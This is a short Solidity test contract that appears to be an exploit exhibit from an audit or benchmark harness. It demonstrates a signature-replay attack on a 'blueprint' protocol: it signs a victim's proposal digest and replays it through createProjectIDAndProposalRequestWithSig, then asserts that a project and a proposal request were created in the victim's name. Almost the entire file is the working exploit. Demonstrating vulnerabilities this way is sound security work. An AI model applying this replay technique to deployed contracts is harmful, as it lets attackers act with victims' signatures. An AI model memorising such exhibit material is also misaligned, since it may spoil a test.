// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address eve = address(0xBEEF);

        _victim(alice);
        _attacker(eve);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project");
        string memory rec = "base64RecParam";
        string memory url = "https://server.example";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequestWithSig(bytes32,string,string,bytes)",
            pid, rec, url, sig
        );

        bool ok = _bypass("replayProposalSignature", address(blueprint), data);
        assertTrue(ok, "replay failed");

        assertEq(blueprint.latestProjectID(alice), pid, "project not created for victim");
        assertTrue(blueprint.latestProposalRequestID(alice) != bytes32(0), "no proposal request");
    }
}
